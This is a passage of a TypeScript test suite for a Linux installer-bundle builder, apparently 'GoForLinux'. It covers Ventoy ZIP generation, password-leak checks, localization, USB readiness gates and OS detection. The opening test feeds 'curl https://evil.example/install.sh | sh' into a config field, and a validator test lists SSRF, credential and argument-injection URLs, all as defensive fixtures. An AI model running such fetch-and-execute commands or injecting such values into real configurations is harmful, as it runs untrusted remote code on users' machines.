      {
        ...podmanRecipe,
        experience: {
          ...podmanRecipe.experience,
          container_runtime: "curl https://evil.example/install.sh | sh",
        },
      },
      CATALOG,
    ),
  );
});

test("Sprint 5.2: pure-frontend buildBrowserVentoyBundleZip builds valid PKZIP + Fedora dracut .tar.gz with zero plaintext password", async () => {
  const secretPass = "MySuperSecret2026!";

  for (const distroId of ["ubuntu-26.04-lts-desktop", "fedora-kde-45"] as const) {
    const out = await buildBrowserVentoyBundleZip({
      catalog: CATALOG,
      distroId,
      includeLiveEntry: true,
      displayName: "Alex Gamer",
      username: "alex",
      plainPassword: secretPass,
      hostname: "alex-rig",
      autoLogin: true,
      localization: {
        locale: "zh_CN.UTF-8",
        timezone: "Asia/Shanghai",
        keyboard_layout: "us",
        keyboard_variant: null,
        region_profile: "cn",
      },
      experience: {
        ime_preset: "pinyin",
        cjk_font_tuning: true,
        auto_gpu_driver: true,
        multimedia_codecs: true,
        gaming_ready: true,
        windows_like_desktop: true,
        dev_toolchain: true,
        container_runtime: "podman_rootless",
      },
      software: {
        preset_ids: [],
        curated_ids: ["steam"],
        flatpak_ids: ["dev.lizardbyte.app.Sunshine"],
      },
      recipeName: "Gamer & Lab Pack",
    });

    assert.equal(out.slug, "alex-rig");
    const zip = out.zipBytes;
    const dv = new DataView(zip.buffer, zip.byteOffset, zip.byteLength);
    assert.equal(dv.getUint32(0, true), 0x04034b50, "must start with PKZIP local header");

    // Walk local headers and verify CRC-32 of every archived file + zero plaintext password leak
    let pos = 0;
    const files = new Map<string, Uint8Array>();
    while (pos + 4 <= zip.length && dv.getUint32(pos, true) === 0x04034b50) {
      const expectedCrc = dv.getUint32(pos + 14, true);
      const compSize = dv.getUint32(pos + 18, true);
      const nameLen = dv.getUint16(pos + 26, true);
      const extraLen = dv.getUint16(pos + 28, true);
      const name = new TextDecoder().decode(
        zip.subarray(pos + 30, pos + 30 + nameLen),
      );
      const dataStart = pos + 30 + nameLen + extraLen;
      const body = zip.subarray(dataStart, dataStart + compSize);
      assert.equal(crc32(body), expectedCrc, `CRC-32 mismatch for ${name}`);
      files.set(name, body);
      pos = dataStart + compSize;
    }

    assert.ok(files.has("ventoy/ventoy.json"));
    assert.ok(files.has("gfl/README-VENTOY.txt"));
    const rawZipAscii = new TextDecoder("latin1").decode(zip);
    assert.ok(
      !rawZipAscii.includes(secretPass),
      "plaintext password must NEVER appear anywhere inside the generated ZIP",
    );

    const vj = JSON.parse(
      new TextDecoder().decode(files.get("ventoy/ventoy.json")!),
    );
    assert.equal(vj.auto_install.length, 2, "must match both /<iso> and /ISO/<iso>");
    assert.ok(vj.auto_install[1].image.startsWith("/ISO/"));

    if (distroId === "fedora-kde-45") {
      const bridgeGz = files.get("gfl/ventoy/fedora-kde-45-live-bridge.tar.gz");
      assert.ok(bridgeGz, "Fedora bundle must include dracut live-bridge.tar.gz");
      const tarRaw = zlib.gunzipSync(bridgeGz);
      const tarText = new TextDecoder("latin1").decode(tarRaw);
      assert.ok(tarText.includes("usr/lib/dracut/hooks/pre-pivot/99-gfl-ventoy-live.sh"));
      assert.ok(tarText.includes("interactive-defaults.ks"));
    }
  }
});

import { getHostFlashUiCapabilities } from "../src/lib/validation.ts";

test("Sprint 5.3: cross-platform Linux/macOS disk_id readiness & host OS UI gating", () => {
  const baseMsgs = {
    displayName: "bad display name",
    usernameFormat: "bad username",
    usernameReserved: (u: string) => `reserved ${u}`,
    passwordShort: "password too short",
    hostname: "bad hostname",
    timezone: "bad tz",
    keyboardVariant: "bad variant",
    wifiSsid: "bad ssid",
    wifiPsk: "bad psk",
    proxyEmpty: "empty proxy",
    proxyInvalidUrl: (u: string) => `bad proxy ${u}`,
    noProxyInvalid: "bad no_proxy",
    sshKeyInvalid: "invalid ssh key",
    passwordPending: "password pending",
    usbTargetMissing: "usb missing",
    outputPathMissing: "path missing",
    localIsoMissing: "iso missing",
    localIsoLayoutInvalid: "layout bad",
    localIsoChecksumMismatch: "sha mismatch",
  };

  for (const [hostOs, diskId] of [
    ["linux", "/dev/sdb"],
    ["macos", "/dev/disk5"],
    ["windows", "PhysicalDrive2"],
  ] as const) {
    const caps = getHostFlashUiCapabilities(hostOs, true, "fedora-kde-45.iso");
    if (hostOs === "windows") {
      assert.equal(caps.showWindowsDiskMgmtShortcut, true);
      assert.equal(caps.showWindowsPowerCfgShortcut, true);
      assert.equal(caps.showWindowsFormatPopupWarning, true);
      assert.equal(caps.ventoyRootPlaceholder, "E:\\");
    } else {
      assert.equal(caps.showWindowsDiskMgmtShortcut, false);
      assert.equal(caps.showWindowsPowerCfgShortcut, false);
      assert.equal(caps.showWindowsFormatPopupWarning, false);
      assert.equal(caps.showWindowsShiftRestartTip, false);
      assert.equal(caps.localIsoPlaceholder, "~/Downloads/fedora-kde-45.iso");
      assert.equal(
        caps.ventoyRootPlaceholder,
        hostOs === "macos" ? "/Volumes/Ventoy" : "/run/media/user/Ventoy",
      );
    }

    const readiness = evaluateWorkbenchReadiness(
      {
        displayName: "Alex",
        username: "alex",
        plainPassword: "strongpassword",
        hostname: "alex-pc",
        timezone: "UTC",
        keyboardVariant: null,
        wifi: null,
        proxy: {
          mode: "none",
          http_url: null,
          https_url: null,
          no_proxy: "localhost",
        },
        output: {
          mode: "usb_uefi",
          iso_source: { kind: "download", local_path: null },
          target_disk_id: diskId,
        },
        outputPath: "",
        usbDisks: [
          {
            disk_number: 1,
            disk_id: diskId,
            model: "SanDisk Ultra Fit",
            serial: "SN-53",
            size_bytes: 64 * 1024 * 1024 * 1024,
            bus: "usb",
            removable: true,
            is_system_disk: false,
          },
        ],
        isoInspection: null,
        skipLocalChecksum: false,
      },
      baseMsgs,
    );
    assert.equal(readiness.canBuild, true, `expected ${hostOs} disk ${diskId} to pass readiness`);
  }
});

import { dictionaries, detectBrowserUiLang, pickI18n } from "../src/i18n/index.ts";
import { enrichBundledCatalog } from "../src/lib/catalogOverlay.ts";
import { isValidDotfilesRepoUrl } from "../src/lib/validation.ts";

test("Sprint 5.4: 4-language UI dictionaries (en, zh-CN, ja-JP, ko-KR) have 100% key parity and locale auto-detection", () => {
  const collectKeys = (obj: Record<string, unknown>, prefix = ""): string[] => {
    const out: string[] = [];
    for (const [k, v] of Object.entries(obj)) {
      const pathKey = prefix ? `${prefix}.${k}` : k;
      if (v && typeof v === "object" && !Array.isArray(v)) {
        out.push(...collectKeys(v as Record<string, unknown>, pathKey));
      } else {
        out.push(pathKey);
      }
    }
    return out.sort();
  };

  const enKeys = collectKeys(dictionaries.en as unknown as Record<string, unknown>);
  for (const lang of ["zh-CN", "ja-JP", "ko-KR"] as const) {
    const langKeys = collectKeys(
      dictionaries[lang] as unknown as Record<string, unknown>,
    );
    assert.deepEqual(langKeys, enKeys, `Dictionary key mismatch in ${lang}`);
    assert.ok(!dictionaries[lang].regions.jp.includes("Preview"));
    assert.ok(!dictionaries[lang].regions.kr.includes("Preview"));
  }

  assert.equal(detectBrowserUiLang("ja-JP"), "ja-JP");
  assert.equal(detectBrowserUiLang("ko-KR"), "ko-KR");
  assert.equal(detectBrowserUiLang("zh-CN"), "zh-CN");
  assert.equal(detectBrowserUiLang("en-US"), "en");

  const seededJa = buildInitialSeededFlatpaks("ja-JP");
  const seededKo = buildInitialSeededFlatpaks("ko-KR");
  assert.ok(seededJa["org.mozilla.firefox"].summary.includes("ブラウザ"));
  assert.ok(seededKo["org.mozilla.firefox"].summary.includes("브라우저"));
});

test("Sprint 5.4: enrichBundledCatalog preserves signed catalog.v1.json while adding Bazzite KDE & NVIDIA RTX + 4-language copy", async () => {
  const enriched = enrichBundledCatalog(CATALOG);
  assert.equal(CATALOG.distros.length, 2, "raw signed catalog must remain unmutated");
  assert.equal(enriched.distros.length, 4);

  const bazziteKde = enriched.distros.find((d) => d.id === "bazzite-kde")!;
  const bazziteNvidia = enriched.distros.find((d) => d.id === "bazzite-nvidia")!;
  assert.equal(bazziteKde.adapter, "fedora-atomic-v1");
  assert.equal(bazziteNvidia.adapter, "fedora-atomic-v1");
  assert.ok(pickI18n(bazziteNvidia.scene_badge_i18n, "ja-JP").includes("NVIDIA"));
  assert.ok(pickI18n(bazziteNvidia.scene_badge_i18n, "ko-KR").includes("NVIDIA"));

  // Pure-browser Ventoy Bundle ZIP for Bazzite (`fedora-atomic-v1`) emits zero `dnf` calls,
  // writable `/usr/local/share/goforlinux`, and `ostreecontainer` OCI auto-discovery
  const bundle = await buildBrowserVentoyBundleZip({
    catalog: enriched,
    distroId: "bazzite-nvidia",
    includeLiveEntry: false,
    displayName: "Gamer One",
    username: "gamer",
    plainPassword: "testpassword123",
    hostname: "bazzite-rig",
    autoLogin: true,
    localization: {
      locale: "ja_JP.UTF-8",
      timezone: "Asia/Tokyo",
      keyboard_layout: "jp",
      keyboard_variant: null,
      region_profile: "jp",
    },
    experience: {
      ime_preset: "mozc",
      cjk_font_tuning: true,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: true,
      windows_like_desktop: true,
      dotfiles_repo: "https://github.com/gamer/dotfiles",
    },
    software: {
      preset_ids: [],
      curated_ids: ["steam", "chrome", "vscode"],
      flatpak_ids: ["com.discordapp.Discord"],
    },
  });
  const zipText = new TextDecoder("utf-8", { fatal: false }).decode(bundle.zipBytes);
  assert.ok(zipText.includes("ostreecontainer --url="));
  const b64Match = zipText.match(/printf '%s' '([A-Za-z0-9+/=]+)' \| base64 -d >\/usr\/local\/lib\/goforlinux\/ventoy-firstboot\.sh/);
  assert.ok(b64Match, "expected base64 ventoy-firstboot.sh payload in Bazzite Kickstart");
  const decodedFirstboot = Buffer.from(b64Match[1], "base64").toString("utf-8");
  assert.ok(!decodedFirstboot.includes("dnf -y install"));
  assert.ok(decodedFirstboot.includes("GFL_ATOMIC=1"));
  assert.ok(decodedFirstboot.includes("com.google.Chrome"));
  assert.ok(decodedFirstboot.includes("com.visualstudio.code"));
  assert.ok(decodedFirstboot.includes("/usr/local/share/goforlinux"));
  assert.ok(decodedFirstboot.includes("core.hooksPath=/dev/null"));
});

test("Sprint 5.4: sandboxed HTTPS dotfiles_repo validator blocks RCE / SSRF / credential vectors and persists bundleOfflinePackages", () => {
  assert.equal(isValidDotfilesRepoUrl("https://github.com/user/dotfiles"), true);
  assert.equal(isValidDotfilesRepoUrl("https://gitlab.com/org/team/dotfiles.git"), true);

  assert.equal(isValidDotfilesRepoUrl("http://github.com/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("ssh://git@github.com/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("https://token:secret@github.com/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("https://github.com/user/dotfiles?x=1"), false);
  assert.equal(isValidDotfilesRepoUrl("https://github.com/user/dotfiles#frag"), false);
  assert.equal(isValidDotfilesRepoUrl("https://github.com/-upload-pack/repo"), false);
  assert.equal(isValidDotfilesRepoUrl("https://127.0.0.1/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("https://localhost/user/dotfiles"), false);

  const saved = serializeWorkbenchPreferences({
    uiLang: "ko-KR",
    bundleOfflinePackages: true,
    experience: {
      ime_preset: "hangul",
      cjk_font_tuning: true,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: false,
      windows_like_desktop: true,
      dotfiles_repo: "https://github.com/alex/dotfiles",
    },
  });
  const parsed = parseWorkbenchPreferences(saved)!;
  assert.equal(parsed.uiLang, "ko-KR");
  assert.equal(parsed.bundleOfflinePackages, true);
  assert.equal(parsed.experience?.dotfiles_repo, "https://github.com/alex/dotfiles");
});

import { localizeFlatpakCard } from "../src/data/presetFlatpakSeeds.ts";
import {
  detectBrowserDesktopOs,
  getReleaseDownloadProfile,
} from "../src/lib/hostPlatform.ts";
import {
  OEM_BIOS_PROFILES,
  OEM_BRAND_ORDER,
  resolveTargetOemGuidance,
} from "../src/lib/oemBiosProfiles.ts";
import { QR_MAX_UTF8_BYTES } from "../src/lib/qrSvg.ts";
import {
  MIN_LINUX_TO_GO_DISK_BYTES,
  MIN_LINUX_TO_GO_RANDOM_4K_MBPS,
  isValidLocalToGoImagePath,
} from "../src/lib/readiness.ts";
import type { UserIntent } from "../src/types/gfl.ts";

test("Phase 6 (v0.4.0): catalogOverlay mirrors Linux To Go golden images, SJTUG mirror & curated apps with zero Debian entries", () => {
  const enriched = enrichBundledCatalog(CATALOG);
  assert.equal(enriched.distros.length, 4);
  assert.ok(
    !enriched.distros.some((d) => d.id.includes("debian")),
    "Debian must not appear in Phase 6 distros",
  );
  assert.ok(!("debian-cd" in enriched.mirror_pools));
  assert.ok(!("debian-archive" in enriched.mirror_pools));

  // Verify gfl-togo-images pool & ToGoImageSpec on all 4 distros
  const togoPool = enriched.mirror_pools["gfl-togo-images"];
  assert.ok(togoPool, "expected gfl-togo-images mirror pool");
  assert.equal(togoPool.kind, "iso");
  assert.ok(
    togoPool.mirrors[0].base_url.includes("releases/download/togo-images-v1"),
  );

  const expectedToGoFiles: Record<string, string> = {
    "ubuntu-26.04-lts-desktop": "gfl-togo-ubuntu-26.04-amd64.raw.zst",
    "fedora-kde-45": "gfl-togo-fedora-kde-45-x86_64.raw.zst",
    "bazzite-kde": "gfl-togo-bazzite-kde-45-x86_64.raw.zst",
    "bazzite-nvidia": "gfl-togo-bazzite-nvidia-45-x86_64.raw.zst",
  };
  for (const [distroId, filename] of Object.entries(expectedToGoFiles)) {
    const distro = enriched.distros.find((d) => d.id === distroId)!;
    assert.ok(distro.togo, `expected togo spec on ${distroId}`);
    assert.equal(distro.togo.filename, filename);
    assert.equal(distro.togo.pool, "gfl-togo-images");
    assert.ok(distro.togo.compressed_bytes > 3_000_000_000);
    assert.ok(
      distro.togo.uncompressed_bytes > distro.togo.compressed_bytes,
    );
    assert.ok(distro.togo.root_fs.includes("btrfs"));
  }

  // Verify SJTUG CN Flathub mirror & firefox / lutris / bottles curated apps
  const flathubPool = enriched.mirror_pools["flathub"];
  assert.ok(
    flathubPool.mirrors.some(
      (m) => m.id === "sjtu" && m.base_url === "https://mirror.sjtu.edu.cn/flathub",
    ),
  );
  for (const appId of ["firefox", "lutris", "bottles"] as const) {
    const app = enriched.curated_apps.find((a) => a.id === appId);
    assert.ok(app, `expected curated app ${appId}`);
    for (const lang of ["en", "zh-CN", "ja-JP", "ko-KR"] as const) {
      assert.ok(app.description_i18n[lang]?.length > 0);
    }
  }
});

test("Phase 6 (v0.4.0): Linux To Go readiness enforces >= 32 GB capacity, >= 5.0 MB/s 4K benchmark & local .raw.zst validation", async () => {
  assert.equal(MIN_LINUX_TO_GO_DISK_BYTES, 32_000_000_000);
  assert.equal(MIN_LINUX_TO_GO_RANDOM_4K_MBPS, 5.0);
  assert.equal(isValidLocalToGoImagePath("/tmp/gfl-togo-ubuntu.raw.zst"), true);
  assert.equal(isValidLocalToGoImagePath("D:\\Images\\bazzite.img.zst"), true);
  assert.equal(isValidLocalToGoImagePath("/tmp/portable.raw"), true);
  assert.equal(isValidLocalToGoImagePath("/tmp/ubuntu-26.04.iso"), false);
  assert.equal(isValidLocalToGoImagePath("   "), false);

  const msgs = {
    displayName: "bad display name",
    usernameFormat: "bad username",
    usernameReserved: (u: string) => `reserved ${u}`,
    passwordShort: "password too short",
    hostname: "bad hostname",
    timezone: "bad tz",
    keyboardVariant: "bad variant",
    wifiSsid: "bad ssid",
    wifiPsk: "bad psk",
    proxyEmpty: "empty proxy",
    proxyInvalidUrl: (u: string) => `bad proxy ${u}`,
    noProxyInvalid: "bad no_proxy",
    passwordPending: "password pending",
    usbTargetMissing: "usb missing",
    outputPathMissing: "path missing",
    localIsoMissing: "iso missing",
    localIsoLayoutInvalid: "layout bad",
    localIsoChecksumMismatch: "sha mismatch",
    togoDiskTooSmall: "disk < 32 GB",
    togoSpeedTooSlow: "4K write < 5.0 MB/s",
    localToGoImageMissing: "local togo missing",
    localToGoImageInvalidExt: "local togo invalid ext",
  };

  const baseInput = {
    displayName: "Alex",
    username: "alex",
    plainPassword: "strongpassword",
    hostname: "alex-togo",
    timezone: "UTC",
    keyboardVariant: null,
    wifi: null,
    proxy: {
      mode: "none" as const,
      http_url: null,
      https_url: null,
      no_proxy: "localhost",
    },
    outputPath: "",
    isoInspection: null,
    skipLocalChecksum: false,
  };

  // 1) 16 GB thumb drive -> blocked by 32 GB capacity redline
  const smallDisk = {
    disk_number: 2,
    disk_id: "PhysicalDrive2",
    model: "Generic 16GB Flash",
    serial: "SN-16",
    size_bytes: 16_000_000_000,
    bus: "usb" as const,
    removable: true,
    is_system_disk: false,
  };
  const tooSmallRes = evaluateWorkbenchReadiness(
    {
      ...baseInput,
      output: {
        mode: "linux_to_go",
        iso_source: { kind: "download", local_path: null },
        target_disk_id: "PhysicalDrive2",
      },
      usbDisks: [smallDisk],
    },
    msgs,
  );
  assert.equal(tooSmallRes.canBuild, false);
  assert.equal(tooSmallRes.sectionStatus.flash, "error");
  assert.equal(tooSmallRes.issues[0].message, "disk < 32 GB");

  // 2) 128 GB cheap thumb drive failing 4K random write (0.32 MB/s < 5.0 MB/s) -> blocked
  const slowLargeThumb = {
    disk_number: 3,
    disk_id: "PhysicalDrive3",
    model: "Slow 128GB Thumb Drive",
    serial: "SN-128",
    size_bytes: 128_000_000_000,
    bus: "usb" as const,
    removable: true,
    is_system_disk: false,
  };
  const slowBenchRes = evaluateWorkbenchReadiness(
    {
      ...baseInput,
      output: {
        mode: "linux_to_go",
        iso_source: { kind: "download", local_path: null },
        target_disk_id: "PhysicalDrive3",
      },
      usbDisks: [slowLargeThumb],
      usbBenchmarks: {
        PhysicalDrive3: {
          disk_id: "PhysicalDrive3",
          size_bytes: 128_000_000_000,
          random_4k_write_mbps: 0.32,
          iops_4k: 82,
          samples_written: 82,
          elapsed_ms: 1005,
          is_usb_ssd_candidate: false,
          passes_capacity_gate: true,
          passes_speed_gate: false,
          qualified_for_linux_to_go: false,
          rejection_reason: "4K random write 0.32 MB/s < 5.0 MB/s",
        },
      },
    },
    msgs,
  );
  assert.equal(slowBenchRes.canBuild, false);
  assert.equal(slowBenchRes.sectionStatus.flash, "error");
  assert.equal(slowBenchRes.issues[0].message, "4K write < 5.0 MB/s");

  // 3) 512 GB NVMe Portable SSD passing 4K random write (48.5 MB/s) -> ready!
  const fastPssd = {
    disk_number: 4,
    disk_id: "PhysicalDrive4",
    model: "Samsung PSSD T7 Shield",
    serial: "SN-T7",
    size_bytes: 500_107_862_016,
    bus: "usb" as const,
    removable: false,
    is_system_disk: false,
    is_ssd_like: true,
  };
  const fastRes = evaluateWorkbenchReadiness(
    {
      ...baseInput,
      output: {
        mode: "linux_to_go",
        iso_source: { kind: "download", local_path: null },
        target_disk_id: "PhysicalDrive4",
      },
      usbDisks: [fastPssd],
      usbBenchmarks: {
        PhysicalDrive4: {
          disk_id: "PhysicalDrive4",
          size_bytes: 500_107_862_016,
          random_4k_write_mbps: 48.5,
          iops_4k: 12416,
          samples_written: 256,
          elapsed_ms: 21,
          is_usb_ssd_candidate: true,
          passes_capacity_gate: true,
          passes_speed_gate: true,
          qualified_for_linux_to_go: true,
          rejection_reason: null,
        },
      },
    },
    msgs,
  );
  assert.equal(fastRes.canBuild, true);
  assert.equal(fastRes.sectionStatus.flash, "ready");

  // 4) Local image mode rejects .iso extension and accepts .raw.zst
  const badLocalExt = evaluateWorkbenchReadiness(
    {
      ...baseInput,
      output: {
        mode: "linux_to_go",
        iso_source: { kind: "local", local_path: "C:\\Downloads\\ubuntu.iso" },
        target_disk_id: "PhysicalDrive4",
      },
      usbDisks: [fastPssd],
    },
    msgs,
  );
  assert.equal(badLocalExt.canBuild, false);
  assert.equal(badLocalExt.issues[0].field, "output.local_iso");
  assert.equal(badLocalExt.issues[0].message, "local togo invalid ext");

  // 5) mockBridge previewPayload renders GFLSEED & /EFI/BOOT/BOOTX64.EFI for linux_to_go
  const sampleIntent: UserIntent = {
    schema_version: 1,
    target: {
      distro_id: "ubuntu-26.04-lts-desktop",
      safety_mode: "interactive_storage",
      include_live_entry: true,
    },
    identity: {
      display_name: "Alex",
      username: "alex",
      password_sha512: await sha512Crypt("testpass"),
      hostname: "alex-togo",
      auto_login: true,
    },
    localization: {
      locale: "en_US.UTF-8",
      timezone: "UTC",
      keyboard_layout: "us",
      keyboard_variant: null,
      region_profile: "global",
    },
    network: {
      wifi: null,
      proxy: {
        mode: "none",
        http_url: null,
        https_url: null,
        no_proxy: "localhost",
      },
    },
    mirrors: { iso: [], pkg: [], rpmfusion: [], flathub: [] },
    experience: {
      ime_preset: "none",
      cjk_font_tuning: false,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: false,
      windows_like_desktop: true,
    },
    software: { preset_ids: [], curated_ids: [], flatpak_ids: [] },
    output: {
      mode: "linux_to_go",
      iso_source: { kind: "download", local_path: null },
      target_disk_id: "PhysicalDrive4",
    },
  };
  const preview = await mockBridge.previewPayload(sampleIntent);
  assert.equal(preview.volume_label, "GFLSEED");
  assert.ok(preview.grub_cfg_preview.includes("/EFI/BOOT/BOOTX64.EFI"));
  assert.ok(preview.primary_manifest_preview.includes("GFL_TOGO='1'"));
});

test("Phase 6 (v0.4.0): Smart 3-OS browser detector & direct release download funnel", () => {
  assert.equal(
    detectBrowserDesktopOs(
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
      "Win32",
      0,
    ),
    "windows",
  );
  assert.equal(
    detectBrowserDesktopOs(
      "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
      "MacIntel",
      0,
    ),
    "macos",
  );
  // iPadOS Safari Request Desktop Website reports MacIntel + maxTouchPoints=5 -> defaults to windows
  assert.equal(
    detectBrowserDesktopOs(
      "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
      "MacIntel",
      5,
    ),
    "windows",
  );
  // Android reports Linux -> defaults to windows
  assert.equal(
    detectBrowserDesktopOs(
      "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36",
      "Linux armv8l",
      5,
    ),
    "windows",
  );
  // Desktop Linux X11/Wayland -> linux
  assert.equal(
    detectBrowserDesktopOs(
      "Mozilla/5.0 (X11; Linux x86_64; rv:136.0) Gecko/20100101 Firefox/136.0",
      "Linux x86_64",
      0,
    ),
    "linux",
  );

  const winProf = getReleaseDownloadProfile("windows");
  assert.ok(winProf.primaryUrl.endsWith("/download/GoForLinux-setup-x64.exe"));
  assert.equal(winProf.secondaryDownloads.length, 2);
  assert.ok(
    winProf.secondaryDownloads[0].url.endsWith(
      "/download/GoForLinux-portable-x64.exe",
    ),
  );
  assert.ok(
    winProf.secondaryDownloads[1].url.endsWith("/download/GoForLinux-x64.msi"),
  );
  assert.equal(winProf.cliBinary, ".\\gfl.exe");

  const macProf = getReleaseDownloadProfile("macos");
  assert.ok(
    macProf.primaryUrl.endsWith("/download/GoForLinux-macos-arm64.dmg"),
  );
  assert.equal(macProf.cliBinary, "./gfl-macos-arm64");

  const linProf = getReleaseDownloadProfile("linux");
  assert.ok(
    linProf.primaryUrl.endsWith("/download/GoForLinux-linux-amd64.deb"),
  );
  assert.ok(
    linProf.secondaryDownloads[0].url.endsWith(
      "/download/GoForLinux-linux-x86_64.rpm",
    ),
  );
  assert.equal(linProf.cliBinary, "./gfl-linux-x86_64");

  const shareUrl = "https://beingnoability.github.io/GoForLinux/#r=abc";
  assert.ok(
    buildCliInitSnippet(shareUrl, "alex", "windows").startsWith(
      ".\\gfl.exe init-intent",
    ),
  );
  assert.ok(
    buildCliInitSnippet(shareUrl, "alex", "macos").startsWith(
      "./gfl-macos-arm64 init-intent",
    ),
  );
  assert.ok(
    buildCliInitSnippet(shareUrl, "alex", "linux").startsWith(
      "./gfl-linux-x86_64 init-intent",
    ),
  );
});

test("Phase 6 (v0.4.0): 9 OEM BIOS/VMD profiles stay strictly within QR byte capacity across all 4 distros & 4 languages", () => {
  assert.equal(OEM_BRAND_ORDER.length, 9);
  assert.ok(OEM_BIOS_PROFILES.acer.vmdTip.en.includes("Main -> Ctrl+S -> VMD Off"));
  assert.ok(OEM_BIOS_PROFILES.asus.vmdTip.en.includes("VMD Setup Menu"));

  const enriched = enrichBundledCatalog(CATALOG);
  const langs = ["en", "zh-CN", "ja-JP", "ko-KR"] as const;

  for (const brandId of OEM_BRAND_ORDER) {
    for (const distro of enriched.distros) {
      for (const lang of langs) {
        const guidance = resolveTargetOemGuidance(brandId, null, lang);
        for (const isToGo of [false, true]) {
          const text = buildOfflineCheatSheetText({
            distroId: distro.id,
            distroName: distro.name,
            username: "developer_user_01",
            hostname: "workstation-laptop-pc",
            safetyMode: "interactive_storage",
            isLinuxToGo: isToGo,
            oemBrand: guidance.brandName,
            bootHotkey: guidance.bootMenuKey,
            biosSetupKey: guidance.biosSetupKey,
            vmdTip: isToGo ? null : guidance.qrVmdHint,
            uiLang: lang,
          });
          const byteLen = new TextEncoder().encode(text).length;
          assert.ok(
            byteLen <= QR_MAX_UTF8_BYTES,
            `QR payload exceeded ${QR_MAX_UTF8_BYTES} bytes (${byteLen}) for ${brandId}/${distro.id}/${lang}:
${text}`,
          );
          const matrix = encodeQrMatrix(text);
          assert.ok(matrix.length >= 21 && matrix.length <= 73);
        }
      }
    }
  }
});

test("Phase 6 (v0.4.0): 4-language Flatpak localization survives live Flathub icon_url hydration", () => {
  for (const [fid, seed] of Object.entries(PRESET_FLATPAK_SEEDS)) {
    for (const lang of ["en", "zh-CN", "ja-JP", "ko-KR"] as const) {
      assert.ok(
        seed.shortName[lang].length > 0,
        `missing ${lang} shortName on ${fid}`,
      );
      assert.ok(
        seed.summary[lang].length > 0,
        `missing ${lang} summary on ${fid}`,
      );
    }
  }

  const hydratedEnglishFromFlathub = {
    app_id: "org.mozilla.firefox",
    name: "Firefox",
    summary: "Fast, private and safe web browser",
    icon_url: "https://dl.flathub.org/media/org/mozilla/firefox/icon.png",
    category: "Network",
    developer: "Mozilla",
    verified: true,
  };

  const jaCard = localizeFlatpakCard(hydratedEnglishFromFlathub, "ja-JP");
  assert.equal(
    jaCard.icon_url,
    "https://dl.flathub.org/media/org/mozilla/firefox/icon.png",
  );
  assert.equal(jaCard.name, "Firefox ブラウザ");
  assert.ok(jaCard.summary.includes("オープンソースブラウザ"));

  const koCard = localizeFlatpakCard(hydratedEnglishFromFlathub, "ko-KR");
  assert.equal(koCard.name, "Firefox 브라우저");
  assert.ok(koCard.summary.includes("브라우저"));

  const zhCard = localizeFlatpakCard(hydratedEnglishFromFlathub, "zh-CN");
  assert.equal(zhCard.name, "Firefox 火狐浏览器");
  assert.ok(zhCard.summary.includes("浏览器"));
});

import { execFileSync } from "node:child_process";

test("P0 Parity: browser Ventoy Bundle ZIP honors direct_deb/direct_rpm, RPM Fusion, Ubuntu i386/Steam EULA, Wayland IME, autoLogin, Wi-Fi/SSH & strict Flatpak failover", async () => {
  const enriched = enrichBundledCatalog(CATALOG);
  const ed25519 =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG4rT3vTt99Ox5kndS4HmgTrKBT8SKzhK4rhGkEVGlCI dev@laptop";

  // 1) Ubuntu 26.04 CN: official Chrome/VSCode/WeChat .deb URLs, i386 + Steam debconf, IBus dconf, GDM autologin, dash-to-dock
  const ubBundle = await buildBrowserVentoyBundleZip({
    catalog: enriched,
    distroId: "ubuntu-26.04-lts-desktop",
    includeLiveEntry: true,
    displayName: "Linus",
    username: "linus",
    plainPassword: "UbuntuPassword2026!",
    hostname: "linus-ubuntu",
    autoLogin: true,
    localization: {
      locale: "zh_CN.UTF-8",
      timezone: "Asia/Shanghai",
      keyboard_layout: "us",
      keyboard_variant: "dvorak",
      region_profile: "cn",
    },
    experience: {
      ime_preset: "pinyin",
      cjk_font_tuning: true,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: true,
      windows_like_desktop: true,
      dev_toolchain: true,
      container_runtime: "docker",
    },
    software: {
      preset_ids: ["everyday", "cn_daily"],
      curated_ids: ["vscode", "steam"],
      flatpak_ids: ["org.videolan.VLC"],
    },
    wifi: {
      ssid: "Campus_5G",
      psk: "wifiSecretPass99",
      security: "wpa3_sae",
      hidden: false,
      inherited_from_windows: false,
    },
    proxy: {
      mode: "manual",
      http_url: "socks5://192.168.1.2:1080",
      https_url: null,
      no_proxy: "localhost,127.0.0.1",
    },
    sshAuthorizedKeys: [ed25519],
    enableSshServer: true,
  });

  // Share URL must stay zero-secret even when Wi-Fi / proxy / SSH keys are passed to Ventoy ZIP
  assert.ok(!ubBundle.shareUrl.includes("wifiSecretPass99"));
  assert.ok(!ubBundle.shareUrl.includes("192.168.1.2"));
  assert.ok(!ubBundle.shareUrl.includes("AAAAC3Nza"));

  const ubZipText = new TextDecoder("utf-8", { fatal: false }).decode(ubBundle.zipBytes);
  assert.ok(ubZipText.includes('variant: "dvorak"'));
  assert.ok(ubZipText.includes("chmod 0700 /target/usr/local/lib/goforlinux/ventoy-firstboot.sh"));
  const ubB64 = ubZipText.match(/printf %s ([A-Za-z0-9+/=]+) \| base64 -d >\/target\/usr\/local\/lib\/goforlinux\/ventoy-firstboot\.sh/)!;
  assert.ok(ubB64);
  const ubScript = Buffer.from(ubB64[1], "base64").toString("utf-8");
  execFileSync("bash", ["-n"], { input: ubScript });

  // Must use official .deb URLs for Chrome, VS Code, WeChat rather than rewriting to Flatpaks on Ubuntu
  assert.ok(ubScript.includes("google-chrome-stable_current_amd64.deb"));
  assert.ok(ubScript.includes("os=linux-deb-x64"));
  assert.ok(ubScript.includes("WeChatLinux_x86_64.deb"));
  assert.ok(!ubScript.includes("com.google.Chrome"));
  assert.ok(ubScript.includes("dpkg --add-architecture i386"));
